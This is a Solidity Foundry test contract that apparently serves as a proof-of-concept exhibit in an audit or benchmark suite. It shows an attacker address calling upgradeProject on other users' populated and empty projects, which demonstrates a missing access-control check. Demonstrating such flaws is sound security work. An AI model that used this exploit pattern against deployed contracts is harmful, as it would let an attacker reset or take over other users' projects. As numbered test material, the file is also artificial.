// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a populated project with a proposal request
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "serverURL");

        // Attacker calls upgradeProject on the populated project (access control bypass)
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("upgradeProject_reset", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should be callable by anyone");

        // Repeat call from attacker succeeds idempotently
        vm.prank(attacker);
        blueprint.upgradeProject(projectId);

        // Fresh empty project created by another user
        address victim2 = address(0xB0B2);
        _victim(victim2);
        vm.prank(victim2);
        bytes32 emptyProjectId = blueprint.createProjectID();

        // Attacker calls upgradeProject on the empty project
        vm.prank(attacker);
        blueprint.upgradeProject(emptyProjectId);
    }
}
